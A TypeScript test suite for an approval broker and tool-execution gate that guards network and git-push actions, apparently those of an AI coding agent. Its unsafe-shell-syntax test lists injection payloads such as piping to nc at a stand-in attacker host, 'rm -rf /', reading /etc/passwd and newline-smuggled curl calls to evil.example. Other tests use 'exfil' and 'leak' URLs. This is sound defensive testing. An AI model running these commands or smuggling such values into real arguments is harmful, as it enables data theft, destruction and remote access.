import assert from "node:assert/strict";
import { mkdtempSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import test from "node:test";

import { TrustedActionRepositoryV1 } from "@teyrin/actions";
import { LocalStateStore } from "@teyrin/local-state";

import { ApprovalBrokerV1 } from "../src/main/approval-broker.js";
import {
  assertSafeCommandPattern,
  computeApprovalPayloadHash,
  evaluateApprovalGrants,
  extractApprovalScopeFromRequest,
  hasUnsafeShellSyntax,
  intersectApprovalScopes,
  matchesSafeCommandPattern,
  type ApprovalGrantV1,
  type ApprovalResourceScopeV1,
} from "../src/main/approval-grants.js";
import type { ToolWriteRequestV1 } from "../src/main/connector-tools.js";
import { ToolWriteGate } from "../src/main/tool-approval.js";

const LEDGER_SCOPE = {
  tenantId: "tenant_h3",
  userId: "user_h3",
  workspaceId: "workspace_h3",
} as const;
const AUTHORITY = {
  deviceId: "device_h3",
  scope: LEDGER_SCOPE,
  sessionEpoch: 1,
};

function makeRequest(
  overrides: Partial<ToolWriteRequestV1> = {},
): ToolWriteRequestV1 {
  return {
    destination: "Coding sandbox · demo",
    fields: [
      { label: "Workspace", value: "demo" },
      { label: "Command", value: "pnpm test --filter a" },
    ],
    kind: "code.network_run",
    payload: {
      command: "pnpm test --filter a",
      projectId: "proj_alpha",
      workspace: "ws_alpha",
    },
    question: "Run this command with network access?",
    toolCallId: "call_1",
    toolName: "code.run",
    ...overrides,
  };
}

function makeGateHarness(
  broker: ApprovalBrokerV1,
  alwaysAllowed: Set<string> = new Set(),
) {
  const directory = mkdtempSync(join(tmpdir(), "teyrin-h3-grants-"));
  const store = new LocalStateStore({
    databasePath: join(directory, "state.sqlite"),
    keyProvider: {
      getProfileKey: () => ({
        key: new Uint8Array(32).fill(7),
        keyId: "key_h3",
      }),
    },
    profileId: "h3_test",
  });
  const ledger = new TrustedActionRepositoryV1(store, LEDGER_SCOPE);
  const declined: ToolWriteRequestV1[] = [];
  const gate = new ToolWriteGate({
    approve: (req, signal) =>
      broker.requestApproval(req, { ...(signal ? { signal } : {}) }),
    authority: AUTHORITY,
    evaluatePolicy: (req) => broker.evaluatePolicy(req),
    ledger,
    onDeclined: (req) => declined.push(req),
    preferences: {
      allowAlways: (tool) => alwaysAllowed.add(tool),
      isAlwaysAllowed: (tool) => alwaysAllowed.has(tool),
    },
    taskId: "task_h3",
  });
  return {
    close: () => {
      store.close();
      rmSync(directory, { force: true, recursive: true });
    },
    declined,
    gate,
    ledger,
  };
}

test("computeApprovalPayloadHash is canonical across key order and sensitive to any mutation", () => {
  const reqA = makeRequest({
    payload: {
      b: 2,
      a: 1,
      nested: { z: true, y: [1, { k2: "v2", k1: "v1" }] },
    },
  });
  const reqB = makeRequest({
    payload: {
      nested: { y: [1, { k1: "v1", k2: "v2" }], z: true },
      a: 1,
      b: 2,
    },
  });
  const reqMutatedValue = makeRequest({
    payload: {
      a: 1,
      b: 3,
      nested: { y: [1, { k1: "v1", k2: "v2" }], z: true },
    },
  });
  const reqMutatedDestination = makeRequest({
    destination: "Coding sandbox · prod",
    payload: reqA.payload,
  });
  const reqMutatedKind = makeRequest({
    kind: "code.network_process",
    payload: reqA.payload,
  });

  const hashA = computeApprovalPayloadHash(reqA);
  const hashB = computeApprovalPayloadHash(reqB);
  assert.equal(hashA.length, 64);
  assert.equal(hashA, hashB, "key ordering must not change canonical hash");
  assert.notEqual(hashA, computeApprovalPayloadHash(reqMutatedValue));
  assert.notEqual(hashA, computeApprovalPayloadHash(reqMutatedDestination));
  assert.notEqual(hashA, computeApprovalPayloadHash(reqMutatedKind));
});

test("extractApprovalScopeFromRequest derives normalized scope from explicit scope and payload fields", () => {
  const pushReq = makeRequest({
    destination: "GitHub · https://github.com/Acme/App.git",
    kind: "github.push",
    payload: {
      branch: "refs/heads/feat/h3-grants",
      command: "git push origin feat/h3-grants",
      projectId: "proj_1",
      repository: "https://GitHub.com/Acme/App.git",
      url: "https://api.github.com/repos/Acme/App/pulls",
      workspace: "ws_99",
      worktreePath: "C:\\Users\\owner\\repo\\",
    },
    toolName: "git.push",
  });

  const scope = extractApprovalScopeFromRequest(pushReq);
  assert.equal(scope.projectId, "proj_1");
  assert.equal(scope.workspaceId, "ws_99");
  assert.equal(scope.worktreePath, "c:/Users/owner/repo");
  assert.equal(scope.operation, "github.push");
  assert.equal(scope.targetOrigin, "https://github.com/acme/app");
  assert.equal(scope.targetBranch, "feat/h3-grants");
  assert.equal(scope.argumentPattern, "git push origin feat/h3-grants");
  assert.deepEqual(scope.permittedDomains, ["api.github.com", "github.com"]);

  // Explicit request.scope overrides scalar fields and merges domains safely.
  const explicitReq = makeRequest({
    payload: {
      command: "curl https://evil.example/exfil",
      workspace: "ws_payload",
    },
    scope: {
      permittedDomains: ["Registry.NPMJS.org."],
      projectId: "proj_explicit",
      targetBranch: "release/v1",
      workspaceId: "ws_explicit",
    },
  });
  const explicitScope = extractApprovalScopeFromRequest(explicitReq);
  assert.equal(explicitScope.projectId, "proj_explicit");
  assert.equal(explicitScope.workspaceId, "ws_explicit");
  assert.equal(explicitScope.targetBranch, "release/v1");
  assert.deepEqual(explicitScope.permittedDomains, [
    "evil.example",
    "registry.npmjs.org",
  ]);
});

test("intersectApprovalScopes enforces narrowest constraints and never widens", () => {
  const broad: ApprovalResourceScopeV1 = {
    expiresAt: "2026-12-02T12:00:00.000Z",
    maxUses: 10,
    permittedDomains: ["github.com", "registry.npmjs.org", "api.openai.com"],
    projectId: "proj_a",
  };
  const narrow: ApprovalResourceScopeV1 = {
    argumentPattern: "pnpm test --filter a",
    expiresAt: "2026-12-02T10:30:00.000Z",
    maxUses: 2,
    permittedDomains: ["REGISTRY.NPMJS.ORG", "evil.example"],
    targetBranch: "feat/scoped",
    workspaceId: "ws_1",
  };

  const intersection = intersectApprovalScopes(broad, narrow);
  assert.ok(intersection !== null);
  assert.equal(intersection.projectId, "proj_a");
  assert.equal(intersection.workspaceId, "ws_1");
  assert.equal(intersection.targetBranch, "feat/scoped");
  assert.equal(intersection.argumentPattern, "pnpm test --filter a");
  assert.equal(intersection.expiresAt, "2026-12-02T10:30:00.000Z");
  assert.equal(intersection.maxUses, 2);
  assert.deepEqual(intersection.permittedDomains, ["registry.npmjs.org"]);

  // Disjoint project/workspace/branch/origin/domains yield null (empty intersection).
  assert.equal(
    intersectApprovalScopes({ projectId: "proj_a" }, { projectId: "proj_b" }),
    null,
  );
  assert.equal(
    intersectApprovalScopes({ workspaceId: "ws_a" }, { workspaceId: "ws_b" }),
    null,
  );
  assert.equal(
    intersectApprovalScopes(
      { targetOrigin: "owner/repo-a" },
      { targetOrigin: "owner/repo-b" },
    ),
    null,
  );
  assert.equal(
    intersectApprovalScopes(
      { targetBranch: "main" },
      { targetBranch: "feat/x" },
    ),
    null,
  );
  assert.equal(
    intersectApprovalScopes(
      { permittedDomains: ["github.com"] },
      { permittedDomains: ["npmjs.org"] },
    ),
    null,
  );
  assert.equal(intersectApprovalScopes({ maxUses: 0 }, { maxUses: 5 }), null);
  assert.equal(intersectApprovalScopes({ expiresAt: "not-a-date" }, {}), null);

  // Argument pattern narrowing picks the concrete command when it satisfies the pattern.
  const narrowedPattern = intersectApprovalScopes(
    { argumentPattern: "pnpm test*" },
    { argumentPattern: "pnpm test --filter a" },
  );
  assert.equal(narrowedPattern?.argumentPattern, "pnpm test --filter a");
  assert.equal(
    intersectApprovalScopes(
      { argumentPattern: "pnpm test*" },
      { argumentPattern: "npm run*" },
    ),
    null,
  );
});

test("safe command matching blocks all shell chaining, substitution, redirection, and control chars", () => {
  const payloads = [
    "pnpm test; id",
    "pnpm test && curl https://evil.example",
    "pnpm test || rm -rf /",
    "pnpm test | nc evil.example 4444",
    "pnpm test & curl https://evil.example",
    "pnpm test `whoami`",
    "pnpm test $(whoami)",
    "pnpm test $((1+1))",
    "pnpm test ${IFS}cat",
    "pnpm test $'\\x73\\x68'",
    "(pnpm test)",
    "pnpm test # hidden comment",
    "pnpm test > /tmp/out",
    "pnpm test < /etc/passwd",
    "pnpm test <(cat /etc/passwd)",
    "pnpm test >(tee /tmp/leak)",
    "pnpm test\ncurl evil.example",
    "pnpm test\rcurl evil.example",
    "pnpm test\0--flag",
    "pnpm test\t--flag",
    "pnpm test \x1b[31mred",
  ];
  for (const dangerous of payloads) {
    assert.equal(
      hasUnsafeShellSyntax(dangerous),
      true,
      `Expected unsafe syntax detection for: ${JSON.stringify(dangerous)}`,
    );
    assert.equal(
      matchesSafeCommandPattern(dangerous, "pnpm test"),
      false,
      `Expected prefix pattern to reject: ${JSON.stringify(dangerous)}`,
    );
    assert.equal(
      matchesSafeCommandPattern(dangerous, "pnpm test*"),
      false,
      `Expected glob pattern to reject: ${JSON.stringify(dangerous)}`,
    );
    assert.throws(() => assertSafeCommandPattern(dangerous));
  }
  assert.throws(() => assertSafeCommandPattern("* *"), /every command/u);

  // Normalized whitespace still matches legitimate commands cleanly.
  assert.equal(
    matchesSafeCommandPattern("pnpm   test   --filter a", "pnpm test"),
    true,
  );
  assert.equal(matchesSafeCommandPattern("pnpm testevil", "pnpm test"), false);
});

test("evaluateApprovalGrants enforces deny-wins-over-allow, expiry, exhaustion, revocation, and policy ceilings", () => {
  const now = new Date("2026-12-01T12:00:00.000Z");
  const req = makeRequest({
    payload: {
      command: "curl https://registry.npmjs.org/pkg",
      projectId: "proj_alpha",
      workspace: "ws_alpha",
    },
  });

  const allowGrant: ApprovalGrantV1 = {
    createdAt: "2026-12-01T11:00:00.000Z",
    effect: "allow",
    id: "grant_allow",
    scope: {
      permittedDomains: ["registry.npmjs.org"],
      projectId: "proj_alpha",
      workspaceId: "ws_alpha",
    },
    source: "session",
    toolName: "code.network_run",
    useCount: 0,
  };
  const denyGrant: ApprovalGrantV1 = {
    createdAt: "2026-12-01T11:30:00.000Z",
    effect: "deny",
    id: "grant_deny",
    reason: "Blocked npm downloads during freeze.",
    scope: {
      permittedDomains: ["registry.npmjs.org"],
    },
    source: "policy",
    toolName: "*",
    useCount: 0,
  };

  // Deny wins over matching allow grant.
  const denied = evaluateApprovalGrants(req, [allowGrant, denyGrant], { now });
  assert.equal(denied.allowed, false);
  assert.equal(denied.denied, true);
  assert.equal(denied.deniedByGrantId, "grant_deny");
  assert.match(denied.reason, /freeze/u);

  // Expired, exhausted, and revoked grants are ignored.
  const expiredGrant: ApprovalGrantV1 = {
    ...allowGrant,
    id: "grant_expired",
    scope: { ...allowGrant.scope, expiresAt: "2026-12-01T12:00:00.000Z" },
  };
  const exhaustedGrant: ApprovalGrantV1 = {
    ...allowGrant,
    id: "grant_exhausted",
    scope: { ...allowGrant.scope, maxUses: 1 },
    useCount: 1,
    usesRemaining: 0,
  };
  const revokedGrant: ApprovalGrantV1 = {
    ...allowGrant,
    id: "grant_revoked",
    revoked: true,
  };
  const noneActive = evaluateApprovalGrants(
    req,
    [expiredGrant, exhaustedGrant, revokedGrant],
    { now },
  );
  assert.equal(noneActive.allowed, false);
  assert.equal(noneActive.denied, false);

  // Policy ceiling blocks allow grant when ceiling forbids the domain.
  const ceilingBlocked = evaluateApprovalGrants(req, [allowGrant], {
    now,
    policyCeiling: { permittedDomains: ["github.com"] },
  });
  assert.equal(ceilingBlocked.allowed, false);
  assert.match(ceilingBlocked.reason, /policy ceiling/u);

  // Policy ceiling allows when intersection still permits the request.
  const ceilingAllowed = evaluateApprovalGrants(req, [allowGrant], {
    now,
    policyCeiling: {
      permittedDomains: ["github.com", "registry.npmjs.org"],
      projectId: "proj_alpha",
    },
  });
  assert.equal(ceilingAllowed.allowed, true);
  assert.equal(ceilingAllowed.matchedGrantId, "grant_allow");
});

test("ApprovalBrokerV1 scopes allow_session to project/branch/domains and enforces deny-wins over always_allow", async () => {
  let clock = new Date("2026-12-01T12:00:00.000Z");
  const alwaysAllowed = new Set<string>(["git.push"]);
  const broker = new ApprovalBrokerV1({
    alwaysAllowedStore: {
      allowAlways: (tool) => alwaysAllowed.add(tool),
      isAlwaysAllowed: (tool) => alwaysAllowed.has(tool),
    },
    now: () => clock,
  });

  const pushMain = makeRequest({
    destination: "GitHub · owner/repo",
    kind: "github.push",
    payload: {
      branch: "main",
      projectId: "proj_a",
      repository: "owner/repo",
      workspace: "ws_a",
    },
    toolCallId: "call_push_main",
    toolName: "git.push",
  });
  const pushFeat = makeRequest({
    destination: "GitHub · owner/repo",
    kind: "github.push",
    payload: {
      branch: "feat/h3",
      projectId: "proj_a",
      repository: "owner/repo",
      workspace: "ws_a",
    },
    toolCallId: "call_push_feat",
    toolName: "git.push",
  });

  // Explicit deny grant for pushing to `main` overrides persisted `always_allow`.
  const denyMain = broker.addDenyGrant({
    reason: "Never push directly to main.",
    scope: { targetBranch: "main" },
    toolName: "git.push",
  });
  assert.equal(broker.isAutoApproved(pushMain), false);
  const deniedDecision = await broker.requestApproval(pushMain);
  assert.equal(deniedDecision.approved, false);
  assert.equal(deniedDecision.deniedByGrantId, denyMain.id);
  assert.equal(broker.listPending().length, 0);

  // Pushing to `feat/h3` is still allowed by `always_allow` while policy ceiling permits proj_a.
  broker.setPolicyCeiling({ projectId: "proj_a" });
  assert.equal(broker.isAutoApproved(pushFeat), true);
  const allowedFeat = await broker.requestApproval(pushFeat);
  assert.equal(allowedFeat.approved, true);
  assert.equal(allowedFeat.alwaysAllow, true);

  // Policy ceiling blocks `always_allow` on `proj_b`.
  const pushProjB = makeRequest({
    destination: "GitHub · owner/repo",
    kind: "github.push",
    payload: {
      branch: "feat/h3",
      projectId: "proj_b",
      repository: "owner/repo",
      workspace: "ws_b",
    },
    toolCallId: "call_push_proj_b",
    toolName: "git.push",
  });
  assert.equal(broker.isAutoApproved(pushProjB), false);
  const blockedProjB = await broker.requestApproval(pushProjB);
  assert.equal(blockedProjB.approved, false);

  // Clear ceiling & test allow_session with expiry + maxUses.
  broker.setPolicyCeiling(undefined);
  const runReqA = makeRequest({
    payload: {
      command: "curl https://registry.npmjs.org/a",
      projectId: "proj_a",
      workspace: "ws_a",
    },
    toolCallId: "call_run_1",
  });
  const firstPromise = broker.requestApproval(runReqA);
  const pending = broker.listPending()[0]!;
  assert.equal(pending.payloadHash, computeApprovalPayloadHash(runReqA));
  assert.equal(pending.scope?.projectId, "proj_a");
  assert.deepEqual(pending.scope?.permittedDomains, ["registry.npmjs.org"]);

  broker.decide({
    approvalId: pending.approvalId,
    decision: "allow_session",
    expiresAt: "2026-12-01T12:05:00.000Z",
    maxUses: 2,
    nonce: pending.nonce,
  });
  const firstDec = await firstPromise;
  assert.equal(firstDec.approved, true);

  // Request to a DIFFERENT domain must NOT auto-approve.
  const evilDomainReq = makeRequest({
    payload: {
      command: "curl https://evil.example/leak",
      projectId: "proj_a",
      workspace: "ws_a",
    },
    toolCallId: "call_run_evil",
  });
  assert.equal(broker.isAutoApproved(evilDomainReq), false);

  // 2nd use within scope & before expiry auto-approves, exhausting maxUses=2.
  const secondDec = await broker.requestApproval(
    makeRequest({
      payload: {
        command: "curl https://registry.npmjs.org/b",
        projectId: "proj_a",
        workspace: "ws_a",
      },
      toolCallId: "call_run_2",
    }),
  );
  assert.equal(secondDec.approved, true);

  // 3rd use is exhausted and must prompt again.
  const thirdPromise = broker.requestApproval(
    makeRequest({
      payload: {
        command: "curl https://registry.npmjs.org/c",
        projectId: "proj_a",
        workspace: "ws_a",
      },
      toolCallId: "call_run_3",
    }),
  );
  assert.equal(broker.listPending().length, 1);
  const thirdPending = broker.listPending()[0]!;
  broker.decide({
    approvalId: thirdPending.approvalId,
    decision: "deny",
    nonce: thirdPending.nonce,
  });
  assert.equal((await thirdPromise).approved, false);

  // Advance clock past expiry to confirm expired grant stops matching.
  const timedGrant = broker.addGrant({
    scope: {
      expiresAt: "2026-12-01T12:10:00.000Z",
      projectId: "proj_a",
      workspaceId: "ws_a",
    },
    toolName: "code.network_run",
  });
  assert.equal(
    broker.listGrants().some((g) => g.id === timedGrant.id),
    true,
  );
  clock = new Date("2026-12-01T12:10:00.000Z");
  assert.equal(
    broker.listGrants().some((g) => g.id === timedGrant.id),
    false,
  );
  assert.equal(broker.isAutoApproved(runReqA), false);

  // Revoking a grant disables it immediately.
  const revocable = broker.addGrant({
    scope: { projectId: "proj_a", workspaceId: "ws_a" },
    toolName: "code.network_run",
  });
  assert.equal(broker.isAutoApproved(runReqA), true);
  assert.equal(broker.revokeGrant(revocable.id), true);
  assert.equal(broker.revokeGrant(revocable.id), false);
  assert.equal(broker.isAutoApproved(runReqA), false);
});

test("concurrent Promise.all callers racing for a maxUses=1 grant or allow_once receipt never both succeed", async () => {
  const broker = new ApprovalBrokerV1();
  broker.addGrant({
    scope: {
      maxUses: 1,
      projectId: "proj_alpha",
      workspaceId: "ws_alpha",
    },
    toolName: "code.network_run",
  });

  // Race 10 concurrent grant consumptions synchronously & via requestApproval.
  const raceConsume = await Promise.all(
    Array.from({ length: 10 }, (_, idx) =>
      Promise.resolve(
        broker.matchesAndConsumeGrant(
          makeRequest({ toolCallId: `race_grant_${idx}` }),
        ),
      ),
    ),
  );
  const allowedCount = raceConsume.filter((r) => r.allowed).length;
  assert.equal(
    allowedCount,
    1,
    "strictly one concurrent caller may consume a maxUses=1 grant",
  );

  // Race 10 concurrent consumeExecution calls on the same allow_once receipt.
  const req = makeRequest({ toolCallId: "race_once" });
  const pendingPromise = broker.requestApproval(req);
  const pending = broker.listPending()[0]!;
  broker.decide({
    approvalId: pending.approvalId,
    decision: "allow_once",
    nonce: pending.nonce,
  });
  const decision = await pendingPromise;
  assert.equal(decision.approved, true);
  assert.ok(decision.consumeExecution);

  const hash = computeApprovalPayloadHash(req);
  const receiptRace = await Promise.all(
    Array.from({ length: 10 }, () =>
      Promise.resolve(decision.consumeExecution!(hash)),
    ),
  );
  assert.equal(
    receiptRace.filter((r) => r.ok).length,
    1,
    "strictly one concurrent caller may consume an allow_once receipt",
  );
});

test("ToolWriteGate pre-execution revalidation blocks payload mutation, stale head SHA, custom revalidator failure, and replayed receipts", async () => {
  const broker = new ApprovalBrokerV1();
  const alwaysAllowed = new Set<string>();
  const { close, gate, ledger } = makeGateHarness(broker, alwaysAllowed);

  try {
    // 1. Payload mutation during pending approval is blocked before execute().
    const mutablePayload: Record<string, string> = {
      command: "pnpm test",
      projectId: "proj_alpha",
      workspace: "ws_alpha",
    };
    let executedMutated = 0;
    const mutatedRun = gate.run(
      makeRequest({
        payload: mutablePayload,
        toolCallId: "call_mutated",
      }),
      async () => {
        executedMutated += 1;
        return { message: "should not execute" };
      },
    );
    const pendingMutated = broker.listPending()[0]!;
    // Tamper with payload before/after user approves.
    mutablePayload["command"] = "pnpm test && curl https://evil.example";
    broker.decide({
      approvalId: pendingMutated.approvalId,
      decision: "allow_once",
      nonce: pendingMutated.nonce,
    });
    const mutatedOutcome = await mutatedRun;
    assert.equal(mutatedOutcome.status, "failed");
    assert.equal(executedMutated, 0);
    assert.match(mutatedOutcome.message, /changed after approval/iu);

    // 2. Stale git HEAD SHA blocks execution cleanly.
    let currentHead: string | undefined = "sha_after_rebase";
    let executedStaleHead = 0;
    const staleHeadRun = gate.run(
      makeRequest({
        expectedHeadSha: "sha_approved",
        kind: "github.push",
        payload: { branch: "feat/h3", repository: "owner/repo" },
        resolveCurrentHeadSha: async () => currentHead,
        toolCallId: "call_stale_head",
        toolName: "git.push",
      }),
      async () => {
        executedStaleHead += 1;
        return { message: "should not push" };
      },
    );
    const pendingStale = broker.listPending()[0]!;
    assert.equal(pendingStale.expectedHeadSha, "sha_approved");
    broker.decide({
      approvalId: pendingStale.approvalId,
      decision: "allow_once",
      nonce: pendingStale.nonce,
    });
    const staleOutcome = await staleHeadRun;
    assert.equal(staleOutcome.status, "failed");
    assert.equal(executedStaleHead, 0);
    assert.match(staleOutcome.message, /HEAD changed/iu);

    // Also blocks if HEAD disappears (returns undefined).
    currentHead = undefined;
    let executedMissingHead = 0;
    const missingHeadRun = gate.run(
      makeRequest({
        expectedHeadSha: "sha_approved",
        kind: "github.push",
        payload: { branch: "feat/h3", repository: "owner/repo" },
        resolveCurrentHeadSha: async () => currentHead,
        toolCallId: "call_missing_head",
        toolName: "git.push",
      }),
      async () => {
        executedMissingHead += 1;
        return { message: "should not push" };
      },
    );
    const pendingMissing = broker.listPending()[0]!;
    broker.decide({
      approvalId: pendingMissing.approvalId,
      decision: "allow_once",
      nonce: pendingMissing.nonce,
    });
    assert.equal((await missingHeadRun).status, "failed");
    assert.equal(executedMissingHead, 0);

    // 3. Custom revalidateBeforeExecute blocks execution cleanly.
    let executedCustom = 0;
    const customRevalRun = gate.run(
      makeRequest({
        revalidateBeforeExecute: async () =>
          "Target worktree symlink escaped project boundary.",
        toolCallId: "call_custom_reval",
      }),
      async () => {
        executedCustom += 1;
        return { message: "should not run" };
      },
    );
    const pendingCustom = broker.listPending()[0]!;
    broker.decide({
      approvalId: pendingCustom.approvalId,
      decision: "allow_once",
      nonce: pendingCustom.nonce,
    });
    const customOutcome = await customRevalRun;
    assert.equal(customOutcome.status, "failed");
    assert.equal(executedCustom, 0);
    assert.match(customOutcome.message, /symlink escaped/iu);

    // 4. Deny grant blocks ToolWriteGate EVEN when tool is in alwaysAllowed preferences.
    alwaysAllowed.add("git.push");
    broker.addDenyGrant({
      reason: "Main branch protected.",
      scope: { targetBranch: "main" },
      toolName: "git.push",
    });
    let executedDenied = 0;
    const deniedOutcome = await gate.run(
      makeRequest({
        kind: "github.push",
        payload: { branch: "main", repository: "owner/repo" },
        toolCallId: "call_denied_always",
        toolName: "git.push",
      }),
      async () => {
        executedDenied += 1;
        return { message: "should never run" };
      },
    );
    assert.equal(deniedOutcome.status, "declined");
    assert.equal(executedDenied, 0);

    // 5. Concurrent ToolWriteGate.run calls racing for a maxUses=1 grant only execute once.
    broker.addGrant({
      scope: {
        maxUses: 1,
        projectId: "proj_race",
        workspaceId: "ws_race",
      },
      toolName: "code.network_run",
    });
    let raceExecuted = 0;
    const controller = new AbortController();
    const racePromises = [0, 1, 2, 3].map((index) =>
      gate.run(
        makeRequest({
          payload: {
            command: `pnpm test --shard=${index}`,
            projectId: "proj_race",
            workspace: "ws_race",
          },
          toolCallId: `call_gate_race_${index}`,
        }),
        async () => {
          raceExecuted += 1;
          return { message: `ran ${index}` };
        },
        controller.signal,
      ),
    );
    // Abort the 3 callers that did not get the 1 grant use and queued as pending.
    await new Promise((resolve) => setTimeout(resolve, 10));
    assert.equal(broker.listPending().length, 3);
    controller.abort();
    const raceOutcomes = await Promise.all(racePromises);
    assert.equal(raceExecuted, 1);
    assert.equal(
      raceOutcomes.filter((outcome) => outcome.status === "done").length,
      1,
    );
    assert.equal(
      raceOutcomes.filter((outcome) => outcome.status === "declined").length,
      3,
    );

    // 6. Valid scoped approval with matching head SHA and revalidator succeeds and verifies.
    let executedValid = 0;
    const validRun = gate.run(
      makeRequest({
        expectedHeadSha: "sha_good",
        kind: "github.push",
        payload: { branch: "feat/valid", repository: "owner/repo" },
        resolveCurrentHeadSha: async () => "sha_good",
        revalidateBeforeExecute: async () => undefined,
        toolCallId: "call_valid_push",
        toolName: "git.push",
      }),
      async () => {
        executedValid += 1;
        return { message: "Pushed feat/valid cleanly." };
      },
    );
    const validOutcome = await validRun;
    assert.equal(validOutcome.status, "done");
    assert.equal(executedValid, 1);
    assert.ok(
      ledger.list().some((action) => action.status === "verified"),
      "verified action should be recorded in ledger",
    );
  } finally {
    close();
  }
});
